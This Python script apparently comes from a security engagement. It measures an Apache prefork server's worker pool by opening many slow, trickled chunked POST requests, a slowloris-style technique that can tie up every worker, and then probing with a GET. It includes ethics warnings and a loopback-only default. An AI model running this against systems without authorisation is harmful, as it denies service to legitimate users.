#!/usr/bin/env python3
"""Estimate the Apache prefork pool size with slow chunked request bodies.

Each holder opens a chunked multipart POST and trickles small chunks, keeping
one prefork child busy.  After the holders are up, a normal GET is sent:
  * GET succeeds  -> at least one worker is still free (pool > holders)
  * GET hangs     -> every worker is occupied (pool <= holders)

This is the probe used during the engagement to observe the stock image's
150-worker pool (holders=149 + GET succeeded).  On the stock image, Apache
spawns children on demand up to MaxRequestWorkers, so large holder counts
can occupy the entire pool.

ETHICS/SAFETY: large holder counts degrade the service while they are held.
Only point this at a system you own or are explicitly authorized to test,
keep the duration short, and prefer the smallest count that answers the
question.  The exploit in this repo does NOT need this probe -- producer and
consumer are pinned with HTTP keep-alive -- this is informational only.

Usage:
  python3 worker_probe.py --url http://host:port/index.php --allow-remote
  python3 worker_probe.py --url ... --allow-remote --counts 1,5,10,60
"""
import argparse
import socket
import ssl
import sys
import threading
import time
import urllib.parse


class Target:
    def __init__(self, url, timeout):
        u = urllib.parse.urlsplit(url)
        if u.scheme not in ("http", "https") or not u.hostname:
            raise ValueError("URL must be http(s)://host[:port]/path")
        self.host = u.hostname
        self.port = u.port or (443 if u.scheme == "https" else 80)
        self.tls = u.scheme == "https"
        self.path = u.path or "/"
        default_port = 443 if self.tls else 80
        self.host_hdr = self.host if self.port == default_port else (
            "%s:%d" % (self.host, self.port))
        self.timeout = timeout

    def connect(self, timeout=None):
        s = socket.create_connection((self.host, self.port),
                                     timeout=timeout or self.timeout)
        if self.tls:
            s = ssl.create_default_context().wrap_socket(
                s, server_hostname=self.host)
        s.settimeout(timeout or self.timeout)
        return s

    def get_status(self, timeout=6):
        try:
            s = self.connect(timeout)
            s.sendall(("GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n"
                       % (self.path, self.host_hdr)).encode())
            data = b""
            s.settimeout(timeout)
            while len(data) < 65536:
                try:
                    c = s.recv(65536)
                except socket.timeout:
                    break
                if not c:
                    break
                data += c
            s.close()
            return (data.split(b"\r\n", 1)[0].decode("latin1", "replace")
                    if data else "NO RESPONSE")
        except OSError as exc:
            return "ERR %r" % (exc,)


class Holder(threading.Thread):
    def __init__(self, target, stop, tick):
        super().__init__(daemon=True)
        self.target, self.stop, self.tick = target, stop, tick
        self.err = None
        self.ready = threading.Event()

    def run(self):
        bnd = b"Z" * 10
        try:
            s = self.target.connect()
            head = ("POST %s HTTP/1.1\r\nHost: %s\r\n"
                    "Content-Type: multipart/form-data; boundary=%s\r\n"
                    "Transfer-Encoding: chunked\r\n\r\n"
                    % (self.target.path, self.target.host_hdr,
                       bnd.decode())).encode()
            first = (b"--" + bnd + b"\r\nContent-Disposition: form-data; "
                     b'name="x"\r\n\r\n' + b"A" * 32)
            s.sendall(head)
            s.sendall(b"%X\r\n" % len(first) + first + b"\r\n")
            self.ready.set()
            while not self.stop.is_set():
                try:
                    s.sendall(b"8\r\nAAAAAAAA\r\n")
                except OSError:
                    break
                self.stop.wait(self.tick)
            try:
                s.close()
            except OSError:
                pass
        except OSError as exc:
            self.err = repr(exc)
            self.ready.set()


def hold_test(target, n, tick, wait, get_timeout):
    stop = threading.Event()
    holders = [Holder(target, stop, tick) for _ in range(n)]
    for h in holders:
        h.start()
        time.sleep(0.01)
    for h in holders:
        h.ready.wait(10)
    time.sleep(wait)
    errors = sum(1 for h in holders if h.err)
    status = target.get_status(get_timeout)
    stop.set()
    for h in holders:
        h.join(2)
    print("holders=%3d errors=%d get=%s" % (n, errors, status), flush=True)
    return status


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", required=True)
    ap.add_argument("--allow-remote", action="store_true")
    ap.add_argument("--counts", default="1,5",
                    help="comma-separated holder counts (default 1,5)")
    ap.add_argument("--tick", type=float, default=15.0,
                    help="seconds between holder keep-alive chunks")
    ap.add_argument("--wait", type=float, default=2.5,
                    help="settle time before the probe GET")
    ap.add_argument("--get-timeout", type=float, default=6.0)
    ap.add_argument("--timeout", type=float, default=20.0)
    args = ap.parse_args()

    target = Target(args.url, args.timeout)
    if target.host not in ("127.0.0.1", "localhost", "::1") and not args.allow_remote:
        ap.error("refusing non-loopback target without --allow-remote")
    counts = [int(x) for x in args.counts.split(",") if x.strip()]
    print("baseline:", target.get_status(), flush=True)
    for n in counts:
        hold_test(target, n, args.tick, args.wait, args.get_timeout)
        time.sleep(1.0)
    print("baseline after:", target.get_status(), flush=True)


if __name__ == "__main__":
    sys.exit(main())
